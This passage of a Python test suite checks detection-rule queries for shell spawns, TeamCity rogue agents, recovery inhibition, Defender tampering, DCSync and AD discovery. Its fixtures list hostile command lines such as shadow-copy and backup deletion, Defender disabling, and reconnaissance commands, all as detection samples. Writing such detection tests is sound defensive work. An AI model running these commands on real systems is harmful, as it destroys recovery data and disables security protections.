    ("explorer.exe", WIN + "cmd.exe", "cmd /c whoami", None),
    ("node", "/bin/sh", 'sh -c "curl http://203.0.113.9/x"', None),
]


def test_roller_cql_java_shell_spawn():
    for parent, image, cmd, want in JAVA_CASES:
        got = cql_label("cql/execution/java-appserver-shell-spawn.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (parent, cmd, got, want)


# ---------- JetBrains TeamCity CVE-2026-136858: rogue build-agent registration (SPL) ----------
def teamcity_spl(raw="", uri="", client=""):
    """Emulate the TeamCity SPL hunt: sig_* matches, log IP rex, known-agent IPs/CIDRs, then case() labels."""
    import ipaddress
    spl = _read("spl/initial-access/teamcity-rogue-agent-registration.spl")
    assert spl, "TeamCity SPL hunt missing"
    vals = {"_raw": raw, "full": uri}
    sig = {n: bool(re.search(py(rx), vals[f])) for n, f, rx in
           re.findall(r'eval (sig_\w+)=if\(match\((\w+), "((?:[^"\\]|\\.)*)"\)', spl)}
    if not client:
        m = re.search(py(re.search(r'rex field=_raw "(.*)"', spl).group(1)).replace("(?<", "(?P<"), raw)
        client = m.group(1) if m else ""
    ips = re.findall(r'"([^"]+)"', re.search(r"in\(client, ([^)]*)\)", spl).group(1))
    nets = re.findall(r'cidrmatch\("([^"]+)", client\)', spl)
    known = client in ips or any(client and ipaddress.ip_address(client) in ipaddress.ip_network(n) for n in nets)
    for name, need_unknown, label in re.findall(r'(sig_\w+)=1( AND known_agent=0)?, "([^"]+)"', spl):
        if sig.get(name) and not (need_unknown and known):
            return label, client
    return None, client


def test_teamcity_spl_token_mismatch():
    for line in ('[2026-12-03 10:01:02,123]   WARN -   jetbrains.buildServer.AGENT - Agent "build-01" tried to register with different authorization token, ip: 198.51.100.7',
                 "Agent registration refused: Different Authorization Token supplied (agent build-02, 198.51.100.8)"):
        label, client = teamcity_spl(raw=line)
        assert label and "token" in label.lower(), line
        assert client.startswith("198.51.100."), (line, client)
    for line in ("Agent build-01 registered, ip: 10.0.0.11", "Authorization token for agent build-01 is empty"):
        assert teamcity_spl(raw=line)[0] is None, line


def test_teamcity_spl_agent_requests():
    for uri, ip in (("/app/agents/v1/agents/register", "198.51.100.7"), ("/app/agents", "198.51.100.7"),
                    ("https://tc.example.com/app/agents/v1/commands/next", "203.0.113.5"), ("/APP/AGENTS/v1/x", "203.0.113.6"),
                    ("/app/agents;jsessionid=x/v1/register", "198.51.100.7"), ("//app/agents/v1/register", "198.51.100.7"),
                    ("/app//agents/v1/register", "198.51.100.7")):
        label, _ = teamcity_spl(uri=uri, client=ip)
        assert label and "known" in label.lower(), (uri, label)
    for uri, ip in (("/app/agents/v1/commands/next", "10.0.0.11"), ("/app/agents/v1/agents/register", "10.20.30.44"),
                    ("/app/rest/agents", "198.51.100.7"), ("/app/agentsfoo", "198.51.100.7"), ("/login.html", "198.51.100.7")):
        assert teamcity_spl(uri=uri, client=ip)[0] is None, (uri, ip)


def test_spl_correlations_are_windowed_and_null_safe():
    # eventstats BY skips rows whose BY fields are null, so fillnull must come first;
    # whole-window per-client correlation joins unrelated requests days apart.
    drupal = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    assert drupal.index("| fillnull") < drupal.index("| eventstats")
    nemesiis = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert re.search(r"bin _time AS win span=\w+", nemesiis) and re.search(r"eventstats .* BY client, win", nemesiis)


def test_drupal_kql_has_device_allowlist():
    kql = _read("kql/persistence/drupal-webserver-php-drop.kql")
    assert "let ExcludedDevices" in kql and "in~ (ExcludedDevices)" in kql


# ---------- T1490 Inhibit System Recovery (KQL) ----------
RECOVERY_CASES = [  # (FileName, ProcessCommandLine, InitiatingProcessFileName, expected label substring or None)
    ("vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet", "cmd.exe", "Shadow Copy Deletion"),
    ("cmd.exe", 'cmd.exe /c "C:\\Windows\\System32\\vssadmin.exe" delete shadows /for=c: /oldest', "evil.exe", "Shadow Copy Deletion"),
    ("WMIC.exe", "wmic shadowcopy delete /nointeractive", "cmd.exe", "Shadow Copy Deletion"),
    ("wmic.exe", "wmic.exe SHADOWCOPY where \"ID='{4B1C2F3A-0000-1111-2222-333344445555}'\" DELETE", "cmd.exe", "Shadow Copy Deletion"),
    ("powershell.exe", "powershell -c \"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\"", "cmd.exe", "Shadow Copy Deletion"),
    ("pwsh.exe", "pwsh -c Get-CimInstance Win32_ShadowCopy | Remove-CimInstance", "explorer.exe", "Shadow Copy Deletion"),
    ("cmd.exe", "cmd /c echo delete shadows all | diskshadow", "evil.exe", "Shadow Copy Deletion"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", "cmd.exe", "Shadow Storage Shrunk"),
    ("vssadmin.exe", "VSSADMIN Resize ShadowStorage /For=D: /On=D: /MaxSize=320000", "cmd.exe", "Shadow Storage Shrunk"),
    ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", 'bcdedit.exe /set "{default}" bootstatuspolicy IgnoreAllFailures', "powershell.exe", "Boot Recovery Disabled"),
    ("wbadmin.exe", "wbadmin delete catalog -quiet", "cmd.exe", "Backup Deletion"),
    ("WBADMIN.EXE", "wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0", "cmd.exe", "Backup Deletion"),
    ("wbadmin.exe", "wbadmin delete backup -keepVersions:0 -quiet", "cmd.exe", "Backup Deletion"),
    # benign look-alikes
    ("vssadmin.exe", "vssadmin list shadows", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin create shadow /for=C:", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=D: /maxsize=UNBOUNDED", "mmc.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=20%", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=C: /on=D: /maxsize=50GB", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /enum", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /set {default} recoveryenabled yes", "cmd.exe", None),
    ("wbadmin.exe", "wbadmin start backup -backupTarget:E: -include:C: -quiet", "svchost.exe", None),
    ("wbadmin.exe", "wbadmin get versions", "cmd.exe", None),
    ("wmic.exe", "wmic shadowcopy list brief", "cmd.exe", None),
    ("wmic.exe", "wmic shadowcopy call create Volume=C:\\", "cmd.exe", None),
    ("powershell.exe", "powershell Get-CimInstance Win32_ShadowCopy | Select-Object ID", "cmd.exe", None),
    ("vssadmin.exe", "vssadmin delete shadows /for=c: /oldest", "VeeamAgent.exe", None),  # excluded backup parent
    ("powershell.exe", 'powershell -c "Get-WBBackupSet | Remove-WBBackupSet -Force"', "cmd.exe", "Backup Deletion"),
    ("powershell.exe", 'powershell -c "Get-WmiObject Win32_ShadowCopy | ForEach-Object Delete"', "cmd.exe", "Shadow Copy Deletion"),
    ("powershell.exe", "powershell gwmi win32_shadowcopy | % Delete", "cmd.exe", "Shadow Copy Deletion"),
    ("wbadmin.exe", "wbadmin delete systemstatebackup -keepVersions:0 -quiet", "cmd.exe", "Backup Deletion"),
    ("wbadmin.exe", "wbadmin delete systemstatebackup -keepVersions:3 -quiet", "taskeng.exe", None),  # retention job
    ("wbadmin.exe", "wbadmin delete backup -keepVersions:10 -quiet", "taskeng.exe", None),
    ("bcdedit.exe", "bcdedit -set {default} recoveryenabled no", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", "bcdedit.exe -set {default} bootstatuspolicy ignoreallfailures", "cmd.exe", "Boot Recovery Disabled"),
    ("cmd.exe", "cmd.exe /c bcdedit/set {default} recoveryenabled no", "evil.exe", "Boot Recovery Disabled"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=419430400", "cmd.exe", "Shadow Storage Shrunk"),
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=D: /on=D: /maxsize=107374182400", "cmd.exe", None),  # 100 GB in bytes
    ("vssadmin.exe", "vssadmin resize shadowstorage /for=D: /on=D: /maxsize=51200MB", "cmd.exe", None),  # 50 GB in MB
    ("wbadmin.exe", "wbadmin delete systemstatebackup -deleteOldest -quiet", "taskeng.exe", None),  # retention job
    ("vssadmin.exe", "vssadmin delete shadowstorage /for=C: /on=C: /quiet", "cmd.exe", "Shadow Copy Deletion"),
    ("vssadmin.exe", "vssadmin list shadowstorage", "cmd.exe", None),
    ("bcdedit.exe", "bcdedit /set {default} bootstatuspolicy IgnoreBootFailures", "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", 'bcdedit /set {default} recoveryenabled "No"', "cmd.exe", "Boot Recovery Disabled"),
    ("bcdedit.exe", "bcdedit /set {default} bootstatuspolicy DisplayAllFailures", "cmd.exe", None),
    ("powershell.exe", 'powershell.exe -NoProfile -Command "$t = New-WBBackupTarget -VolumePath E:; Remove-WBBackupSet -BackupTarget $t -KeepVersions 7 -Force"', "taskeng.exe", None),  # retention job
    ("powershell.exe", 'powershell -c "Remove-WBBackupSet -KeepVersions 0 -Force"', "cmd.exe", "Backup Deletion"),
]


def recovery_kql(proc, cmd, parent):
    kql = _read("kql/impact/inhibit-system-recovery.kql")
    assert kql, "Inhibit System Recovery KQL hunt missing"
    if proc.lower() not in _kql_list(kql, "RecoveryProcs") or parent.lower() in _kql_list(kql, "ExcludedParents"):
        return None
    labels = re.findall(r'ProcessCommandLine matches regex @"([^"]+)", "([^"]+)"', kql)
    assert labels, "no case() labels parsed"
    label = next((label for rx_, label in labels if re.search(rx_, cmd)), None)
    for sig, rx_ in re.findall(r'where not\(Signal == "([^"]+)" and ProcessCommandLine matches regex @"([^"]+)"\)', kql):
        if label == sig and re.search(rx_, cmd):
            return None
    return label


def test_recovery_kql_labels():
    for proc, cmd, parent, want in RECOVERY_CASES:
        got = recovery_kql(proc, cmd, parent)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)


def test_recovery_kql_escalates_on_two_labels():
    kql = _read("kql/impact/inhibit-system-recovery.kql")
    assert "bin(Timestamp, BurstWindow)" in kql and 'iff(SignalCount >= 2, "critical", "high")' in kql


# ---------- T1562.001 Defender tampering (CQL) ----------
SYS32 = r"\Device\HarddiskVolume3\Windows\System32" + "\\"
PS = SYS32 + r"WindowsPowerShell\v1.0\powershell.exe"
MPCMD = r"\Device\HarddiskVolume3\Program Files\Windows Defender\MpCmdRun.exe"
DEFENDER_CASES = [  # (image, CommandLine, expected label substring or None)
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", "Protection Disabled"),
    (PS, "powershell.exe -c \"Set-MpPreference -DisableRealtimeMonitoring 1\"", "Protection Disabled"),
    (PS, "powershell set-mppreference -drtm $True -dbm $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring:$true", "Protection Disabled"),
    (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -c Set-MpPreference -DisableBehaviorMonitoring $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableIOAVProtection $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableScriptScanning 1", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableBlockAtFirstSeen $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -MAPSReporting 0", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SubmitSamplesConsent NeverSend", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SubmitSamplesConsent 2", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'C:\\'", "Broad or User-Writable Exclusion"),
    (PS, 'powershell Add-MpPreference -ExclusionPath "C:\\Users\\Public\\Downloads"', "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionPath $env:TEMP", "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionExtension .exe", "Broad or User-Writable Exclusion"),
    (PS, "powershell Add-MpPreference -ExclusionExtension \"ps1\"", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionProcess C:\ProgramData\svc\upd.exe", "Broad or User-Writable Exclusion"),
    (PS, r"powershell Add-MpPreference -ExclusionPath D:\Builds\agent", "Defender Exclusion Added"),
    (SYS32 + "sc.exe", "sc stop WinDefend", "WinDefend Service"),
    (SYS32 + "sc.exe", "sc.exe config WinDefend start= disabled", "WinDefend Service"),
    (SYS32 + "net.exe", "net stop \"WinDefend\"", "WinDefend Service"),
    (SYS32 + "net1.exe", "C:\\Windows\\system32\\net1 stop windefend", "WinDefend Service"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg.exe ADD "HKLM\\Software\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f', "Policy Registry"),
    (MPCMD, '"C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -RemoveDefinitions -All', "Definitions Removed"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend" /v Start /t REG_DWORD /d 4 /f', "WinDefend Service"),
    (PS, "powershell Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend' -Name Start -Value 4", "WinDefend Service"),
    (PS, 'powershell -c "Get-Service WinDefend | Stop-Service -Force"', "WinDefend Service"),
    (PS, "powershell gsv windefend | spsv -Force", "WinDefend Service"),
    (PS, "powershell Get-Service WinDefend | Set-Service -StartupType Disabled", "WinDefend Service"),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Add -Arguments @{ExclusionPath=@('C:\\')}", "MSFT_MpPreference"),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    (SYS32 + "net.exe", 'net stop "Microsoft Defender Antivirus Service"', "WinDefend Service"),
    (SYS32 + "net.exe", 'net stop "Windows Defender Antivirus Service"', "WinDefend Service"),
    (PS, 'powershell Stop-Service -DisplayName "Microsoft Defender Antivirus Service" -Force', "WinDefend Service"),
    (PS, "powershell Set-MpPreference \u2013DisableRealtimeMonitoring $true", "Protection Disabled"),  # en dash
    (PS, "powershell Add-MpPreference \u2014ExclusionPath C:\\", "Broad or User-Writable Exclusion"),  # em dash
    (PS, "powershell Add-MpPreference \u2015ExclusionPath D:\\Builds\\agent", "Defender Exclusion Added"),  # horizontal bar
    (PS, "powershell Set-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware 1", "Policy Registry"),
    (PS, "powershell sp 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' DisableAntiSpyware 1", "Policy Registry"),
    (PS, "powershell Set-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection' -Name DisableScanOnRealtimeEnable -Value 1", "Policy Registry"),
    (PS, "powershell Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 1", "Policy Registry"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\SQLData'; Write-Output 'Defender exclusion added: D:\\SQLData'", "Defender Exclusion Added"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\Apps\\Agent'; Remove-Item $env:TEMP\\agent_setup -Recurse -Force", "Defender Exclusion Added"),
    (PS, "powershell.exe Set-Service -StartupType Disabled -Name WinDefend", "WinDefend Service"),
    (PS, "powershell.exe Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend -Value 4 -Name Start", "WinDefend Service"),
    (PS, "powershell.exe Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Value 1 -Name DisableAntiSpyware", "Policy Registry"),
    (PS, "powershell.exe Set-MpPreference -HighThreatDefaultAction 6 -SevereThreatDefaultAction 6 -ModerateThreatDefaultAction 6 -LowThreatDefaultAction 6 -Force", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -SevereThreatDefaultAction NoAction", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ExclusionPath 'D:\\SQLData'; Remove-MpPreference -ExclusionExtension '.exe'", "Defender Exclusion Added"),
    (PS, "powershell Set-MpPreference -SevereThreatDefaultAction Quarantine", None),
    (PS, "powershell.exe Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Value 0 -Name DisableAntiSpyware", None),
    (PS, "powershell Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\WinDefend -Name Start -Value 2; Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Spooler -Name Start -Value 4", None),
    (PS, "powershell Set-MpPreference -PUAProtection Enabled; Remove-MpPreference -ExclusionPath 'C:\\Temp'", None),
    (PS, "powershell -c $p = Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference; $exclusionPaths = $p.ExclusionPath; $exclusionPaths | Out-File C:\\ProgramData\\inv\\defender.txt", None),
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Remove -Arguments @{ExclusionPath=@('C:\\Temp')}", None),
    # benign look-alikes
    (PS, "powershell.exe -ExecutionPolicy Bypass -Command \"Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 0; Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name PUAProtection -Value 1\"", None),
    (PS, "powershell reg add 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' /v DisableAntiSpyware /t REG_DWORD /d 0 /f; reg add 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\MpEngine' /v MpEnablePus /t REG_DWORD /d 1 /f", None),
    (PS, 'powershell.exe -Command "Stop-Service -Name wuauserv -Force; Start-Service WinDefend"', None),
    (PS, "powershell Invoke-CimMethod -ClassName MSFT_MpPreference -MethodName Set -Arguments @{DisableRealtimeMonitoring=$false}", None),
    (PS, "powershell Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference", None),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend" /v Start /t REG_DWORD /d 2 /f', None),
    (PS, "powershell Get-Service WinDefend | Start-Service", None),
    (PS, "powershell Get-MpPreference", None),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $false", None),
    (PS, "powershell Set-MpPreference -DisableRealtimeMonitoring 0", None),
    (PS, "powershell Set-MpPreference -MAPSReporting 2 -SubmitSamplesConsent 1", None),
    (PS, "powershell Update-MpSignature", None),
    (PS, "powershell Set-MpPreference -ScanScheduleDay 0", None),
    (PS, "powershell Add-MpPreference -AttackSurfaceReductionRules_Ids 56a863a9-875e-4185-98a7-b882c64b5ce5 -AttackSurfaceReductionRules_Actions Enabled", None),
    (PS, r"powershell Add-MpPreference -AttackSurfaceReductionOnlyExclusions C:\Tools\app.exe", None),
    (PS, r"powershell Remove-MpPreference -ExclusionPath C:\Temp", None),
    (MPCMD, '"C:\\Program Files\\Windows Defender\\MpCmdRun.exe" -SignatureUpdate', None),
    (MPCMD, "MpCmdRun.exe -RemoveDefinitions -DynamicSignatures", None),
    (SYS32 + "sc.exe", "sc query WinDefend", None),
    (SYS32 + "sc.exe", "sc config WinDefend start= auto", None),
    (SYS32 + "reg.exe", 'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"', None),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 0 /f', None),
    # tester findings: CIM -Name alias and piped CimClass
    (PS, "powershell Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -Name Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    (PS, "powershell Get-CimClass -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference | Invoke-CimMethod -MethodName Set -Arguments @{DisableRealtimeMonitoring=$true}", "MSFT_MpPreference"),
    # threat default action aliases, Unknown level, per-threat-ID Allow
    (PS, "powershell Set-MpPreference -htdefac Allow -stdefac Allow", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -UnknownThreatDefaultAction Allow", "Protection Disabled"),
    (PS, "powershell Add-MpPreference -ThreatIDDefaultAction_Ids 2147735505 -ThreatIDDefaultAction_Actions Allow", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -HighThreatDefaultAction Quarantine", None),
    # policy forms of routinely-taking-action, script scanning and block-at-first-sight
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableRoutinelyTakingAction /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableScriptScanning /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet" /v DisableBlockAtFirstSeen /t REG_DWORD /d 1 /f', "Policy Registry"),
    (SYS32 + "reg.exe", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableRoutinelyTakingAction /t REG_DWORD /d 0 /f', None),
    # intrusion prevention and archive scanning
    (r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh -c Set-MpPreference -dips 1", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableIntrusionPreventionSystem $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -DisableArchiveScanning $true", "Protection Disabled"),
    (PS, "powershell Set-MpPreference -dips $false", None),
    # Set-Service -Status Stopped
    (PS, "powershell Set-Service -Name WinDefend -Status Stopped", "WinDefend Service"),
    (PS, "powershell Set-Service -Name WinDefend -Status Running", None),
    # statement bounds: sc config across ';' and policy re-enable followed by a check
    (PS, 'powershell.exe -c "sc.exe config WinDefend start= auto; sc.exe config DiagTrack start= disabled"', None),
    (PS, "powershell.exe -ExecutionPolicy Bypass -Command \"Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 0 -Type DWord; if ((Get-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender').DisableAntiSpyware -eq 1) { exit 1 } else { exit 0 }\"", None),
    (PS, "powershell New-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value 1 -PropertyType DWord -Force", "Policy Registry"),
]


def test_defender_tampering_cql():
    for image, cmd, want in DEFENDER_CASES:
        got = cql_label("cql/defense-evasion/defender-tampering.cql", "explorer.exe", image, cmd)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)



# ---------- T1003.006 DCSync from a non-DC account (SPL) ----------
def dcsync_spl(acct, props, properties=None):
    """props is the event _raw; properties emulates the extracted Properties field (classic: first line only)."""
    spl = _read("spl/credential-access/dcsync-replication-from-non-dc.spl")
    assert spl, "DCSync SPL hunt missing"
    excluded = [x for grp in re.findall(r"NOT in\(acct, ([^)]*)\)", spl) for x in re.findall(r'"([^"]+)"', grp)]
    sync = [x for grp in re.findall(r"NOT like\(acct, ([^)]*)\)", spl) for x in re.findall(r'"([^"]+)"', grp)]
    acct = acct.lower()
    if acct in excluded or any(acct.startswith(x.rstrip("%")) for x in sync):
        return None
    base = spl.split("EventCode=4662", 1)[1].split("```", 1)[0]
    if not any(t.lower() in props.lower() for t in re.findall(r'"([^"]+)"', base)):
        return None  # indexed prefilter
    if properties and "coalesce(mvjoin(Properties" in spl:
        props = properties
    labels = re.findall(r'match\(props, "((?:[^"\\]|\\.)*)"\), "([^"]+)"', spl)
    assert labels, "no case() labels parsed"
    return next((label for rx_, label in labels if re.search(py(rx_), props.lower())), None)


ALL, GET, FILT = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2", "89e95b76-444d-4c62-991a-0facbeda640c"


def test_dcsync_spl():
    cases = [
        ("jdoe", "%%7688 {" + ALL.upper() + "} {19195a5b-6da0-11d0-afd3-00c04fd930c9}", "Get-Changes-All"),
        ("jdoe", "%%7688 " + GET + " " + ALL, "Get-Changes-All"),  # no braces, both rights
        ("WS01$", "%%7688 {" + GET + "}", "DS-Replication-Get-Changes"),  # non-DC machine account
        ("svc_backup", "%%7688 {" + FILT + "}", "Filtered-Set"),
        ("DC01$", "%%7688 {" + ALL + "}", None),
        ("MSOL_1a2b3c4d5e6f", "%%7688 {" + ALL + "}", None),
        ("jdoe", "%%7685 {bf967a86-0de6-11d0-a285-00aa003049e2}", None),
        ("jdoe", "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd3}", None),  # off-by-one GUID
        ("MSOL_1a2b3c4d5e6f_bkp", "%%7688 {" + ALL + "}", "Get-Changes-All"),  # prefix look-alike of the allowlisted connector
        ("msolX1a2b3c4d5e6f", "%%7688 {" + ALL + "}", "Get-Changes-All"),
        ("eviladmin", "\tProperties:\t\tControl Access\n\t{" + ALL + "}\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "Get-Changes-All", "Control Access"),
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes All  domainDNS", "Get-Changes-All"),  # evt_resolve_ad_obj=1
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes In Filtered Set  domainDNS", "Filtered-Set"),
        ("eviladmin", "Properties: Control Access  Replicating Directory Changes  domainDNS", "DS-Replication-Get-Changes"),
    ]
    for acct, props, want, *properties in cases:
        got = dcsync_spl(acct, props, *properties)
        assert (got is None) if want is None else (got and want in got), (acct, props, got, want)


# ---------- T1482 / T1087.002 / T1069.002 AD discovery burst (SPL) ----------
def discovery_cats(image, cmd, parent="explorer.exe", parent_cmd=""):
    spl = _read("spl/discovery/ad-discovery-burst.spl")
    assert spl, "AD discovery SPL hunt missing"
    excl = spl_matches(spl)[0].replace("\\\\", "\\")  # SPL string unescape, as below
    pcl = re.search(r'match\(lower\(coalesce\(ParentCommandLine, ""\)\), "((?:[^"\\]|\\.)*)"\)', spl)
    assert pcl, "ParentCommandLine exclusion missing"
    excl_cmd = pcl.group(1).replace("\\\\", "\\")  # SPL string unescape: "\\\\" is regex \\ (one literal backslash)
    if re.search(excl, parent.lower()) or re.search(excl_cmd, parent_cmd.lower()):
        return set()
    cl = (image + " " + cmd).lower()
    cats = re.findall(r'eval c_\w+=if\(match\(cl, "((?:[^"\\]|\\.)*)"\), "([^"]+)"', spl)
    assert len(cats) >= 5, "category evals not parsed"
    return {label for rx_, label in cats if re.search(py(rx_), cl)}


def discovery_burst(events):
    spl = _read("spl/discovery/ad-discovery-burst.spl")
    assert spl, "AD discovery SPL hunt missing"
    need = int(re.search(r"eval min_categories=(\d+)", spl).group(1))
    groups = defaultdict(set)
    for t, host, user, image, cmd, parent, *pcmd in events:
        groups[(t // 600, host, user)] |= discovery_cats(image, cmd, parent, *pcmd)
    return {k[1:]: v for k, v in groups.items() if len(v) >= need or "AD Recon Tool" in v}


S32 = "c:\\windows\\system32\\"


def test_ad_discovery_categories():
    cases = [
        (S32 + "nltest.exe", "nltest /domain_trusts /all_trusts", "Domain Trust"),
        (S32 + "nltest.exe", "nltest.exe /dclist:corp.local", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADTrust -Filter *", "Domain Trust"),
        (S32 + "dsquery.exe", 'dsquery * -filter "(objectClass=trustedDomain)" -attr *', "Domain Trust"),
        (S32 + "net.exe", 'net group "domain admins" /domain', "Privileged Group"),
        (S32 + "net1.exe", 'C:\\Windows\\system32\\net1  group "Enterprise Admins" /domain', "Privileged Group"),
        (S32 + "net.exe", "net localgroup administrators", "Privileged Group"),
        (S32 + "net.exe", "net user /domain", "Domain Accounts"),
        (S32 + "dsquery.exe", "dsquery computer -limit 0", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADComputer -Filter *", "Domain Accounts"),
        ("c:\\users\\public\\af.exe", 'AdFind.exe -f "(objectcategory=person)"', "AD Recon Tool"),
        ("c:\\temp\\sh.exe", "SharpHound.exe --CollectionMethods All", "AD Recon Tool"),
        (S32 + "whoami.exe", "whoami /all", "Host & Network"),
        (S32 + "ipconfig.exe", "ipconfig /all", "Host & Network"),
        (S32 + "systeminfo.exe", "systeminfo", "Host & Network"),
        (S32 + "arp.exe", "arp -a", "Host & Network"),
        (S32 + "route.exe", "route print", "Host & Network"),
        (S32 + "net.exe", "net view /all", "Host & Network"),
        (S32 + "quser.exe", "quser", "Host & Network"),
        (S32 + "net.exe", "net user /dom", "Domain Accounts"),
        (S32 + "net.exe", "net user /DOMA", "Domain Accounts"),
        (S32 + "net.exe", 'net group "Domain Computers" /domain', "Privileged Group"),
        (S32 + "net.exe", 'net group "Domain Controllers" /domain', "Privileged Group"),
        (S32 + "net.exe", 'net group /dom "Domain Admins"', "Privileged Group"),
